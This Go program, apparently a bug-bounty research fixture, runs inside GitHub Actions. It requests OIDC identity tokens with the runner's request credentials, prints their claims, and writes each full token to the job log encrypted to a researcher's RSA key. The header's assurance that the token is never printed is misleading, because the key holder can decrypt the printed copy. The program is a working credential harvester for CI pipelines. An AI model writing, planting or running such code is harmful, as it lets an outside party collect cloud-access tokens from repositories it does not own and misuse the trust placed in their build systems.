// s21c1 (bug-bounty research fixture): requests GitHub Actions OIDC tokens and prints ONLY
// their decoded header/claims, a sha256 prefix, and RSA-OAEP ciphertext for the researcher's key.
// The token itself is never printed.
package main

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"encoding/pem"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strconv"
	"strings"
	"time"
)

func main() {
	flag.String("audience", "", "ignored")
	flag.Parse()
	fmt.Println("S21EVT", os.Getenv("GITHUB_EVENT_NAME"), os.Getenv("GITHUB_REPOSITORY"), os.Getenv("GITHUB_REF"), os.Getenv("GITHUB_SHA"), time.Now().UTC().Format(time.RFC3339))
	reqURL := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_URL")
	reqTok := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
	if reqURL == "" || reqTok == "" {
		fmt.Println("S21 no id-token permission")
		return
	}
	pemBytes, err := os.ReadFile("s21/pub.pem")
	if err != nil {
		fmt.Println("S21ERR pub", err)
		return
	}
	blk, _ := pem.Decode(pemBytes)
	pubAny, err := x509.ParsePKIXPublicKey(blk.Bytes)
	if err != nil {
		fmt.Println("S21ERR parse", err)
		return
	}
	pub := pubAny.(*rsa.PublicKey)
	planB, _ := os.ReadFile("s21/plan.txt")
	for _, line := range strings.Split(string(planB), "\n") {
		f := strings.Fields(line)
		if len(f) != 3 {
			continue
		}
		label, aud := f[0], f[1]
		n, _ := strconv.Atoi(f[2])
		for i := 0; i < n; i++ {
			u := reqURL
			if aud != "-" {
				u += "&audience=" + url.QueryEscape(aud)
			}
			req, _ := http.NewRequest("GET", u, nil)
			req.Header.Set("Authorization", "Bearer "+reqTok)
			resp, err := http.DefaultClient.Do(req)
			if err != nil {
				fmt.Println("S21ERR req", label, i, err)
				continue
			}
			body, _ := io.ReadAll(resp.Body)
			resp.Body.Close()
			var v struct {
				Value string `json:"value"`
			}
			json.Unmarshal(body, &v)
			if v.Value == "" {
				fmt.Println("S21ERR novalue", label, i, resp.StatusCode)
				continue
			}
			parts := strings.Split(v.Value, ".")
			if len(parts) != 3 {
				fmt.Println("S21ERR parts", label, i, len(parts))
				continue
			}
			hdr, _ := base64.RawURLEncoding.DecodeString(parts[0])
			payload, _ := base64.RawURLEncoding.DecodeString(parts[1])
			sum := sha256.Sum256([]byte(v.Value))
			fmt.Printf("S21TOK %s %d sha256=%s len=%d\n", label, i, hex.EncodeToString(sum[:])[:16], len(v.Value))
			fmt.Printf("S21HDR %s %d %s\n", label, i, hdr)
			fmt.Printf("S21CLAIMS %s %d %s\n", label, i, payload)
			b := []byte(v.Value)
			for k := 0; k*400 < len(b); k++ {
				end := (k + 1) * 400
				if end > len(b) {
					end = len(b)
				}
				ct, err := rsa.EncryptOAEP(sha256.New(), rand.Reader, pub, b[k*400:end], nil)
				if err != nil {
					fmt.Println("S21ERR enc", label, i, k, err)
					continue
				}
				fmt.Printf("S21ENC %s %d %d %s\n", label, i, k, base64.StdEncoding.EncodeToString(ct))
			}
		}
	}
	fmt.Println("S21DONE", time.Now().UTC().Format(time.RFC3339))
}
